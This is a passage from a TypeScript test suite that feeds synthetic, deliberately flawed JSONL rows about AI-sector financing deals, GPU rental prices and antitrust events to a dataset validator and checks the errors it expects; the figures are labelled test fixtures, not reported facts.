        `${[
          JSON.stringify({
            deal_id: 'deal-p4y-valid',
            deal_name: 'Valid SPV Control Row',
            deal_type: 'off_balance_sheet_spv',
            sponsor_org_id: 'meta-ai',
            counterparty_orgs: ['Blue Owl Capital Inc.'],
            counterparty_org_ids: ['blue-owl'],
            spv_or_vehicle_name: 'Beignet Investor LLC',
            announced_date: '2025-10-01',
            as_of_date: '2025-12-31',
            sec_accession_number: '0001326801-26-000018',
            evidence_tier: 'E1_DISCLOSED_EXACT',
            deal_status: 'active',
            circular_flow_direction: 'not_applicable',
            principal_or_commitment_usd_b: 27.294,
            sponsor_equity_share_pct: 20,
            gaap_accounting_mechanism: ['ASC_810_VIE_non_consolidation', 'residual_value_guarantee'],
            on_balance_sheet_recognized_usd_b: 1.826,
            off_balance_sheet_contingent_usd_b: 31.815,
            include_in_net_off_bs_sum: true,
            secondary_source_ids: ['src-meta-ai-10q-q3-fy2026'],
            economic_risk_holder_notes: 'Control row satisfying all seven Pass 4y invariants.',
            source_id: 'src-meta-ai-10k-fy2025'
          }),
          JSON.stringify({
            deal_id: 'deal-p4y-dup-and-dates',
            deal_name: 'Duplicate Arrays & Reversed Date',
            deal_type: 'gpu_collateralized_debt',
            sponsor_org_id: 'coreweave',
            counterparty_orgs: ['NVIDIA'],
            counterparty_org_ids: ['nvidia', 'nvidia'],
            announced_date: '2026-09-01',
            as_of_date: '2026-01-01',
            evidence_tier: 'E2_DISCLOSED_QUALITATIVE',
            principal_or_commitment_usd_b: 5.0,
            gaap_accounting_mechanism: ['non_recourse_gpu_debt', 'non_recourse_gpu_debt'],
            secondary_source_ids: ['src-nvidia-10k-fy2026', 'src-nvidia-10k-fy2026'],
            include_in_net_off_bs_sum: false,
            economic_risk_holder_notes: 'Triggers duplicate arrays and as_of_date < announced_date.',
            source_id: 'src-nvidia-10q-q3-fy2027'
          }),
          JSON.stringify({
            deal_id: 'deal-p4y-bad-hist',
            deal_name: 'Historical Benchmark Leaking Into 2026 Off-BS',
            deal_type: 'circular_equity_compute_loop',
            sponsor_org_id: 'microsoft',
            counterparty_orgs: ['OpenAI'],
            counterparty_org_ids: ['openai'],
            announced_date: '2000-09-30',
            as_of_date: '2004-05-17',
            evidence_tier: 'E1_DISCLOSED_EXACT',
            deal_status: 'historical_benchmark',
            circular_flow_direction: 'credit_guarantee_to_hardware_demand',
            principal_or_commitment_usd_b: 1.148,
            gaap_accounting_mechanism: ['ASC_606_equity_cloud_commit'],
            include_in_net_off_bs_sum: true,
            economic_risk_holder_notes: 'Historical benchmark improperly included in 2026 net off-BS sum.',
            source_id: 'src-nvidia-10q-q3-fy2027'
          }),
          JSON.stringify({
            deal_id: 'deal-p4y-bad-spv',
            deal_name: 'SPV Missing Vehicle & Mechanism',
            deal_type: 'off_balance_sheet_spv',
            sponsor_org_id: 'nvidia',
            counterparty_orgs: ['OpenAI'],
            counterparty_org_ids: ['openai'],
            spv_or_vehicle_name: null,
            announced_date: '2026-08-01',
            as_of_date: '2026-10-25',
            sec_accession_number: '0001045810-26-000101',
            principal_or_commitment_usd_b: 105.0,
            gaap_accounting_mechanism: ['ASC_606_equity_cloud_commit'],
            include_in_net_off_bs_sum: true,
            economic_risk_holder_notes: 'Missing vehicle name and SPV/VIE/RVG/ASC-815 accounting mechanism.',
            source_id: 'src-nvidia-10q-q3-fy2027'
          }),
          JSON.stringify({
            deal_id: 'deal-p4y-bad-depr',
            deal_name: 'Depreciation Misclassified as Debt',
            deal_type: 'depreciation_life_extension',
            sponsor_org_id: 'amazon',
            counterparty_orgs: ['Amazon'],
            counterparty_org_ids: ['amazon'],
            announced_date: '2025-01-01',
            as_of_date: '2025-12-31',
            sec_accession_number: '0001018724-26-000004',
            principal_or_commitment_usd_b: 0,
            gaap_accounting_mechanism: ['ASC_606_equity_cloud_commit'],
            include_in_net_off_bs_sum: true,
            economic_risk_holder_notes:
              'Income-statement shift missing useful_life mechanism and flagged as off-BS debt.',
            source_id: 'src-amazon-10k-fy2025'
          }),
          JSON.stringify({
            deal_id: 'deal-p4y-bad-circular-and-e1',
            deal_name: 'Circular Missing Flow/FK & E1 Missing Accession/Date',
            deal_type: 'circular_equity_compute_loop',
            sponsor_org_id: 'nvidia',
            counterparty_orgs: ['OpenAI'],
            counterparty_org_ids: [],
            announced_date: '2026-08-01',
            as_of_date: null,
            sec_accession_number: null,
            evidence_tier: 'E1_DISCLOSED_EXACT',
            circular_flow_direction: 'not_applicable',
            principal_or_commitment_usd_b: 20.0,
            gaap_accounting_mechanism: ['ASC_606_equity_cloud_commit'],
            include_in_net_off_bs_sum: false,
            economic_risk_holder_notes: 'Triggers circular flow/FK guard and E1 SEC accession/date guard.',
            source_id: 'src-nvidia-10q-q3-fy2027'
          })
        ].join('\n')}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.location.includes('deal-p4y-valid'))).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p4y-dup-and-dates') &&
            e.message.includes('duplicate gaap_accounting_mechanism')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p4y-dup-and-dates') &&
            e.message.includes('duplicate counterparty_org_ids')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p4y-dup-and-dates') &&
            e.message.includes('duplicate secondary_source_ids')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p4y-dup-and-dates') &&
            e.message.includes('as_of_date (2026-01-01) precedes announced_date (2026-09-01)')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p4y-bad-hist') &&
            e.message.includes('deal_status="historical_benchmark" must set include_in_net_off_bs_sum=false')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p4y-bad-spv') &&
            e.message.includes('requires non-null spv_or_vehicle_name')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p4y-bad-spv') &&
            e.message.includes('ASC_815_credit_derivative_guarantee')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p4y-bad-depr') &&
            e.message.includes('requires useful_life_extension or useful_life_shortening_reversal')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p4y-bad-depr') &&
            e.message.includes('deal_type="depreciation_life_extension" must set include_in_net_off_bs_sum=false')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p4y-bad-circular-and-e1') &&
            e.message.includes('requires circular_flow_direction != "not_applicable"')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p4y-bad-circular-and-e1') &&
            e.message.includes('requires at least 1 counterparty_org_ids entry')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p4y-bad-circular-and-e1') &&
            e.message.includes('requires non-null as_of_date')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p4y-bad-circular-and-e1') &&
            e.message.includes('requires non-null sec_accession_number')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4y #8-#11 enforce credit-chain dedup, channel anti-double-counting, completeness & 2008 benchmark isolation', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4y-p416-'))
    try {
      copyRepoToTmp(tmp)
      writeFileSync(
        join(tmp, 'data', 'macro', 'structured-financing-deals.jsonl'),
        `${[
          JSON.stringify({
            deal_id: 'deal-p416-valid-channel',
            deal_name: 'Valid Insurer Credit Channel Control',
            deal_type: 'insurer_pension_credit_channel',
            sponsor_org_id: 'apollo-global',
            counterparty_orgs: ['Apollo / Athene'],
            counterparty_org_ids: ['apollo-global'],
            announced_date: '2026-09-30',
            as_of_date: '2026-09-30',
            evidence_tier: 'E1_DISCLOSED_EXACT',
            principal_or_commitment_usd_b: 1073.599,
            gaap_accounting_mechanism: ['private_letter_rating_naic_rbc'],
            include_in_net_off_bs_sum: false,
            ultimate_risk_holder_classes: ['life_insurer_general_account', 'reinsurer_offshore_bermuda'],
            rating_regime: 'private_letter_rating',
            covenant_and_redemption_notes: '87% deferred annuities carry surrender charges.',
            liquidity_mismatch_severity: 'moderate',
            contagion_analog_classification: 'hybrid_bifurcated',
            economic_risk_holder_notes: 'Valid P4.16 control row satisfying all 11 Pass 4y invariants.',
            source_id: 'src-meta-ai-10k-fy2025',
            sec_accession_number: '0001858681-26-000067'
          }),
          JSON.stringify({
            deal_id: 'deal-p416-dup-holders',
            deal_name: 'Duplicate Risk Holders',
            deal_type: 'private_credit_dc_financing',
            sponsor_org_id: 'blue-owl',
            counterparty_orgs: ['Blue Owl'],
            counterparty_org_ids: ['blue-owl'],
            announced_date: '2026-06-01',
            as_of_date: '2026-09-30',
            evidence_tier: 'E2_DISCLOSED_QUALITATIVE',
            principal_or_commitment_usd_b: 15.0,
            gaap_accounting_mechanism: ['rule_144a_private_placement'],
            include_in_net_off_bs_sum: false,
            ultimate_risk_holder_classes: ['private_credit_fund', 'private_credit_fund'],
            covenant_and_redemption_notes: 'Closed-end commitment vehicle.',
            liquidity_mismatch_severity: 'low',
            contagion_analog_classification: '2001_equity_contained',
            economic_risk_holder_notes: 'Triggers Pass 4y #8 duplicate ultimate_risk_holder_classes.',
            source_id: 'src-meta-ai-10k-fy2025'
          }),
          JSON.stringify({
            deal_id: 'deal-p416-bad-channel-sum',
            deal_name: 'Channel Double Counting Into Off-BS Sum',
            deal_type: 'insurer_pension_credit_channel',
            sponsor_org_id: 'blackstone',
            counterparty_orgs: ['Blackstone'],
            counterparty_org_ids: ['blackstone'],
            announced_date: '2026-09-30',
            as_of_date: '2026-09-30',
            evidence_tier: 'E2_DISCLOSED_QUALITATIVE',
            principal_or_commitment_usd_b: 480.0,
            gaap_accounting_mechanism: ['bank_nbfi_credit_line_leverage'],
            include_in_net_off_bs_sum: true,
            ultimate_risk_holder_classes: ['semi_liquid_bdc_interval'],
            covenant_and_redemption_notes: 'Quarterly 5% tender cap.',
            liquidity_mismatch_severity: 'high',
            contagion_analog_classification: 'hybrid_bifurcated',
            economic_risk_holder_notes: 'Triggers Pass 4y #9 include_in_net_off_bs_sum guard.',
            source_id: 'src-meta-ai-10k-fy2025'
          }),
          JSON.stringify({
            deal_id: 'deal-p416-incomplete-dc',
            deal_name: 'Incomplete Private Credit DC Row',
            deal_type: 'private_credit_dc_financing',
            sponsor_org_id: 'blackrock',
            counterparty_orgs: ['BlackRock'],
            counterparty_org_ids: ['blackrock'],
            announced_date: '2026-07-21',
            as_of_date: '2026-07-21',
            evidence_tier: 'E2_DISCLOSED_QUALITATIVE',
            principal_or_commitment_usd_b: 40.0,
            gaap_accounting_mechanism: ['rule_144a_private_placement'],
            include_in_net_off_bs_sum: false,
            ultimate_risk_holder_classes: [],
            covenant_and_redemption_notes: null,
            liquidity_mismatch_severity: 'not_applicable',
            contagion_analog_classification: 'not_applicable',
            economic_risk_holder_notes: 'Triggers all four Pass 4y #10 completeness errors.',
            source_id: 'src-meta-ai-10k-fy2025'
          }),
          JSON.stringify({
            deal_id: 'deal-p416-bad-2008',
            deal_name: 'Unisolated 2008 Benchmark Row',
            deal_type: 'private_credit_dc_financing',
            sponsor_org_id: 'other-industry',
            counterparty_orgs: ['US Shadow Banking Benchmark'],
            counterparty_org_ids: ['other-industry'],
            announced_date: '2007-07-01',
            as_of_date: '2008-12-31',
            evidence_tier: 'E1_DISCLOSED_EXACT',
            deal_status: 'active',
            principal_or_commitment_usd_b: 1200.0,
            gaap_accounting_mechanism: ['abs_cmbs_securitization'],
            include_in_net_off_bs_sum: true,
            ultimate_risk_holder_classes: ['bank_syndicate'],
            covenant_and_redemption_notes: 'Overnight ABCP rollover run benchmark.',
            liquidity_mismatch_severity: 'acute',
            contagion_analog_classification: 'historical_2008_benchmark',
            economic_risk_holder_notes: 'Triggers Pass 4y #11 historical_2008_benchmark isolation guards.',
            source_id: 'src-meta-ai-10k-fy2025',
            sec_accession_number: '0000000000-00-000000'
          })
        ].join('\n')}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.location.includes('deal-p416-valid-channel'))).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p416-dup-holders') &&
            e.message.includes('duplicate ultimate_risk_holder_classes')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p416-bad-channel-sum') &&
            e.message.includes('deal_type="insurer_pension_credit_channel" must set include_in_net_off_bs_sum=false')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p416-incomplete-dc') &&
            e.message.includes('requires at least 1 ultimate_risk_holder_classes entry')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p416-incomplete-dc') &&
            e.message.includes('requires liquidity_mismatch_severity != "not_applicable"')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p416-incomplete-dc') &&
            e.message.includes('requires contagion_analog_classification != "not_applicable"')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p416-incomplete-dc') &&
            e.message.includes('requires non-null covenant_and_redemption_notes')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p416-bad-2008') &&
            e.message.includes('requires deal_status="historical_benchmark"')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'structured_financing_deals' &&
            e.location.includes('deal-p416-bad-2008') &&
            e.message.includes('must set include_in_net_off_bs_sum=false')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4d isolates llm_api_token rows and Pass 4z enforces all 7 GPU spot/secondary invariants', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4z-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })

      appendFileSync(
        join(tmp, 'data', 'observations', 'pricing-perf.jsonl'),
        `${[
          // Valid GPU rental row (must produce 0 errors)
          JSON.stringify({
            point_id: 'gpu-p4z-valid-rental',
            pricing_kind: 'gpu_cloud_rental',
            model_id: null,
            provider_host: 'vast-ai',
            observed_at: '2026-12-26',
            gpu_generation: 'H100',
            gpu_form_factor: 'SXM5-80GB-test-valid',
            gpu_count_per_unit: 1,
            vram_gb_per_gpu: 80,
            pricing_tier: 'on_demand',
            gpu_hourly_usd: 3.12,
            gpu_hourly_p25_usd: 2.5,
            gpu_hourly_min_usd: 1.94,
            gpu_sample_size_n: 5,
            evidence_tier: 'E1_DISCLOSED_EXACT',
            source_id: 'src-epoch-ai-chip-sales-2026-12-26'
          }),
          // Pass 4d: llm_api_token missing model_id and leaking GPU fields
          JSON.stringify({
            point_id: 'pt-p4d-bad-llm-null-model',
            pricing_kind: 'llm_api_token',
            model_id: null,
            provider_host: 'openrouter',
            observed_at: '2026-12-26',
            price_input_per_m_usd: 1.0,
            price_output_per_m_usd: 3.0,
            blended_3to1_usd: 1.5,
            gpu_generation: 'H100',
            gpu_hourly_usd: 2.5,
            source_id: 'src-epoch-ai-chip-sales-2026-12-26'
          }),
          // Pass 4z #1: GPU row leaking model_id + LLM prices
          JSON.stringify({
            point_id: 'gpu-p4z-bad-isolation',
            pricing_kind: 'gpu_cloud_rental',
            model_id: 'openai/gpt-4o',
            provider_host: 'vast-ai',
            observed_at: '2026-12-26',
            price_input_per_m_usd: 2.5,
            gpu_generation: 'H100',
            gpu_form_factor: 'iso-test',
            pricing_tier: 'on_demand',
            gpu_hourly_usd: 3.0,
            evidence_tier: 'E1_DISCLOSED_EXACT',
            source_id: 'src-epoch-ai-chip-sales-2026-12-26'
          }),
          // Pass 4z #2: Rental carrying secondary price and missing hourly
          JSON.stringify({
            point_id: 'gpu-p4z-bad-exclusivity',
            pricing_kind: 'gpu_cloud_rental',
            model_id: null,
            provider_host: 'vast-ai',
            observed_at: '2026-12-26',
            gpu_generation: 'H100',
            gpu_form_factor: 'excl-test',
            pricing_tier: 'resale_secondary_card',
            gpu_hourly_usd: null,
            gpu_secondary_price_usd: 18000,
            evidence_tier: 'E4_EMPIRICAL_FORENSIC',
            source_id: 'src-epoch-ai-chip-sales-2026-12-26'
          }),
          // Pass 4z #3: Quartile inversion (min > p25 > median)
          JSON.stringify({
            point_id: 'gpu-p4z-bad-quartiles',
            pricing_kind: 'gpu_cloud_rental',
            model_id: null,
            provider_host: 'vast-ai',
            observed_at: '2026-12-26',
            gpu_generation: 'H100',
            gpu_form_factor: 'q-test',
            pricing_tier: 'on_demand',
            gpu_hourly_usd: 2.0,
            gpu_hourly_p25_usd: 3.0,
            gpu_hourly_min_usd: 4.0,
            evidence_tier: 'E1_DISCLOSED_EXACT',
            source_id: 'src-epoch-ai-chip-sales-2026-12-26'
          }),
          // Pass 4z #4: RunPod $0.50 unavailable-SKU sentinel leak
          JSON.stringify({
            point_id: 'gpu-p4z-bad-runpod-sentinel',
            pricing_kind: 'gpu_cloud_rental',
            model_id: null,
            provider_host: 'runpod-community',
            observed_at: '2026-12-26',
            gpu_generation: 'MI300X',
            gpu_form_factor: 'OAM-192GB',
            pricing_tier: 'community_p2p',
            gpu_hourly_usd: 0.5,
            evidence_tier: 'E1_DISCLOSED_EXACT',
            source_id: 'src-epoch-ai-chip-sales-2026-12-26'
          }),
          // Pass 4z #5: Duplicate composite tuple (duplicates valid row)
          JSON.stringify({
            point_id: 'gpu-p4z-bad-dup',
            pricing_kind: 'gpu_cloud_rental',
            model_id: null,
            provider_host: 'vast-ai',
            observed_at: '2026-12-26',
            gpu_generation: 'H100',
            gpu_form_factor: 'SXM5-80GB-test-valid',
            pricing_tier: 'on_demand',
            gpu_hourly_usd: 3.5,
            evidence_tier: 'E1_DISCLOSED_EXACT',
            source_id: 'src-epoch-ai-chip-sales-2026-12-26'
          }),
          // Pass 4z #6: Pre-launch B200 date
          JSON.stringify({
            point_id: 'gpu-p4z-bad-launch-date',
            pricing_kind: 'gpu_cloud_rental',
            model_id: null,
            provider_host: 'lambda',
            observed_at: '2024-01-15',
            gpu_generation: 'B200',
            gpu_form_factor: 'HGX-8x-180GB',
            pricing_tier: 'on_demand',
            gpu_hourly_usd: 7.69,
            evidence_tier: 'E1_DISCLOSED_EXACT',
            source_id: 'src-epoch-ai-chip-sales-2026-12-26'
          }),
          // Pass 4z #7: Invalid sample size (rejected by Zod positive int)
          JSON.stringify({
            point_id: 'gpu-p4z-bad-sample-n',
            pricing_kind: 'gpu_cloud_rental',
            model_id: null,
            provider_host: 'vast-ai',
            observed_at: '2026-12-26',
            gpu_generation: 'H100',
            gpu_form_factor: 'n-test',
            pricing_tier: 'on_demand',
            gpu_hourly_usd: 3.0,
            gpu_sample_size_n: 0,
            evidence_tier: 'E1_DISCLOSED_EXACT',
            source_id: 'src-epoch-ai-chip-sales-2026-12-26'
          })
        ].join('\n')}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.location.includes('gpu-p4z-valid-rental'))).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('pt-p4d-bad-llm-null-model') &&
            e.message.includes('pricing_kind="llm_api_token" requires non-null model_id')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('pt-p4d-bad-llm-null-model') &&
            e.message.includes('must keep gpu_generation, gpu_hourly_usd, and gpu_secondary_price_usd null')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('gpu-p4z-bad-isolation') &&
            e.message.includes('must keep model_id and all LLM token price fields null')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('gpu-p4z-bad-exclusivity') &&
            e.message.includes('gpu_cloud_rental requires gpu_hourly_usd in (0, 100]')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('gpu-p4z-bad-exclusivity') &&
            e.message.includes('must keep gpu_secondary_price_usd null')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('gpu-p4z-bad-quartiles') &&
            e.message.includes('gpu_hourly_p25_usd (3) exceeds gpu_hourly_usd (2)')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('gpu-p4z-bad-quartiles') &&
            e.message.includes('gpu_hourly_min_usd (4) exceeds upper bound (3)')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('gpu-p4z-bad-runpod-sentinel') && e.message.includes('RunPod sentinel guard')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('gpu-p4z-bad-dup') && e.message.includes('duplicate GPU pricing_perf tuple')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('gpu-p4z-bad-launch-date') &&
            e.message.includes('precedes B200 commercial-launch floor (2024-09-01)')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.pass === 'schema' && e.message.includes('gpu_sample_size_n'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  test('Pass 4p antitrust_merger_ruling and Pass 4y #12-#14 enforce governance isolation, goodwill bounds, and retention denominators', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4y-p417-'))
    try {
      copyRepoToTmp(tmp)
      appendFileSync(
        join(tmp, 'data', 'macro', 'policy-social-events.jsonl'),
        `${[
          JSON.stringify({
            event_id: 'pse-p417-valid-antitrust',
            date: '2026-12-17',
            country_iso2: 'US',
            jurisdiction: 'United States (FTC / DOJ)',
            category: 'antitrust_merger_ruling',
            impact_direction: 'constraining',
            docket_or_statute_id: 'TEST-FTC-DOJ-2026-12-17',
            legal_posture: 'statutory_rule_or_guidance',
            content_modality: 'infrastructure_non_ip',
            linked_org_ids: ['nvidia'],
            summary: 'Valid antitrust_merger_ruling control event.',
            source_id: 'src-meta-ai-10k-fy2025'
          }),
          JSON.stringify({
            event_id: 'pse-p417-bad-antitrust',
            date: '2026-12-18',
            country_iso2: 'US',
            jurisdiction: 'United States (FTC)',
            category: 'antitrust_merger_ruling',
            impact_direction: 'constraining',
            docket_or_statute_id: null,
            legal_posture: null,
            content_modality: 'code',
            linked_org_ids: [],
            summary: 'Invalid antitrust_merger_ruling missing docket/posture/org and leaking copyright modality.',
            source_id: 'src-meta-ai-10k-fy2025'
          })
        ].join('\n')}\n`
      )
      appendFileSync(
        join(tmp, 'data', 'macro', 'structured-financing-deals.jsonl'),
        `${[
          JSON.stringify({
            deal_id: 'deal-p417-valid-revacq',
            deal_name: 'Valid Reverse Acquihire Control',
            deal_type: 'reverse_acquihire_license_hire',
            sponsor_org_id: 'nvidia',
            counterparty_orgs: ['Test Target'],
            counterparty_org_ids: ['groq'],
            announced_date: '2025-12-24',
            as_of_date: '2026-01-25',
            evidence_tier: 'E1_DISCLOSED_EXACT',
            principal_or_commitment_usd_b: 17.0,
            gaap_accounting_mechanism: ['ASC_805_goodwill_workforce_acquihire'],
            include_in_net_off_bs_sum: false,
            governance_workaround_type: 'ip_license_plus_hire',
            goodwill_recognized_usd_b: 14.4,
            hsr_notified_flag: 'no_unreported',
            regulatory_review_status: 'policy_statement_tightened',
            economic_risk_holder_notes: 'Valid reverse acquihire control row satisfying all 14 Pass 4y checks.',
            source_id: 'src-nvidia-10k-fy2026',
            sec_accession_number: '0001045810-26-000021'
          }),
          JSON.stringify({
            deal_id: 'deal-p417-valid-f4',
            deal_name: 'Valid Form 4 Control',
            deal_type: 'secondary_tender_or_insider_liquidity',
            sponsor_org_id: 'nvidia',
            counterparty_orgs: ['Test Executive'],
            counterparty_org_ids: ['nvidia'],
            announced_date: '2024-06-14',
            as_of_date: '2026-12-26',
            evidence_tier: 'E1_DISCLOSED_EXACT',
            principal_or_commitment_usd_b: 1.5,
            gaap_accounting_mechanism: ['SEC_rule_10b5_1_insider_disposition'],
            include_in_net_off_bs_sum: false,
            governance_workaround_type: 'form4_10b5_1_executive_sale',
            insider_retention_pct: 95.0,
            economic_risk_holder_notes: 'Valid Form 4 control row with mandatory DEF 14A retention denominator.',
            source_id: 'src-nvidia-10k-fy2026',
            sec_accession_number: '0001045810-26-000021'
          }),
          JSON.stringify({
            deal_id: 'deal-p417-bad-revacq',
            deal_name: 'Invalid Reverse Acquihire',
            deal_type: 'reverse_acquihire_license_hire',
            sponsor_org_id: 'nvidia',
            counterparty_orgs: ['Test Target'],
            counterparty_org_ids: [],
            announced_date: '2025-12-24',
            as_of_date: '2026-01-25',
            evidence_tier: 'E2_DISCLOSED_QUALITATIVE',
            principal_or_commitment_usd_b: 6.6,
            gaap_accounting_mechanism: ['ASC_805_goodwill_workforce_acquihire'],
            include_in_net_off_bs_sum: true,
            governance_workaround_type: 'not_applicable',
            goodwill_recognized_usd_b: 8.0,
            hsr_notified_flag: 'not_applicable',
            regulatory_review_status: 'not_applicable',
            economic_risk_holder_notes: 'Triggers Pass 4y #12 and all #13 reverse-acquihire invariants.',
            source_id: 'src-meta-ai-10k-fy2025'
          }),
          JSON.stringify({
            deal_id: 'deal-p417-bad-f4',
            deal_name: 'Invalid Form 4 Missing Retention',
            deal_type: 'secondary_tender_or_insider_liquidity',
            sponsor_org_id: 'nvidia',
            counterparty_orgs: ['Test Executive'],
            counterparty_org_ids: ['nvidia'],
            announced_date: '2024-06-14',
            as_of_date: '2026-12-26',
            evidence_tier: 'E2_DISCLOSED_QUALITATIVE',
            principal_or_commitment_usd_b: 1.0,
            gaap_accounting_mechanism: ['SEC_rule_10b5_1_insider_disposition'],
            include_in_net_off_bs_sum: true,
            governance_workaround_type: 'form4_10b5_1_executive_sale',
            insider_retention_pct: null,
            economic_risk_holder_notes: 'Triggers Pass 4y #12 and #14 missing insider_retention_pct.',
            source_id: 'src-meta-ai-10k-fy2025'
          })
        ].join('\n')}\n`
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.location.includes('pse-p417-valid-antitrust'))).toBe(false)
      expect(rep.errors.some((e) => e.location.includes('deal-p417-valid-revacq'))).toBe(false)
      expect(rep.errors.some((e) => e.location.includes('deal-p417-valid-f4'))).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('pse-p417-bad-antitrust') &&
            e.message.includes('antitrust_merger_ruling events require non-null docket_or_statute_id')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('pse-p417-bad-antitrust') &&
            e.message.includes('antitrust_merger_ruling events require at least 1 linked_org_ids entry')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('pse-p417-bad-antitrust') &&
            e.message.includes('protecting v_copyright_litigation_timeline')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('deal-p417-bad-revacq') &&
            e.message.includes('deal_type="reverse_acquihire_license_hire" must set include_in_net_off_bs_sum=false')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('deal-p417-bad-revacq') &&
            e.message.includes('requires governance_workaround_type != "not_applicable"')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('deal-p417-bad-revacq') &&
            e.message.includes('requires hsr_notified_flag != "not_applicable"')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('deal-p417-bad-revacq') &&
            e.message.includes('requires regulatory_review_status != "not_applicable"')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('deal-p417-bad-revacq') &&
            e.message.includes('requires at least 1 counterparty_org_ids entry')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('deal-p417-bad-revacq') &&
            e.message.includes('goodwill_recognized_usd_b (8) exceeds principal_or_commitment_usd_b (6.6)')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('deal-p417-bad-f4') &&
            e.message.includes(
              'deal_type="secondary_tender_or_insider_liquidity" must set include_in_net_off_bs_sum=false'
            )
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('deal-p417-bad-f4') && e.message.includes('requires non-null insider_retention_pct')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4aa enforces macro_labor_series uniqueness, canonical units, bounds, period granularity, YTD/forecast isolation, and required segment', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4aa-'))
    try {
      copyRepoToTmp(tmp)
      appendFileSync(
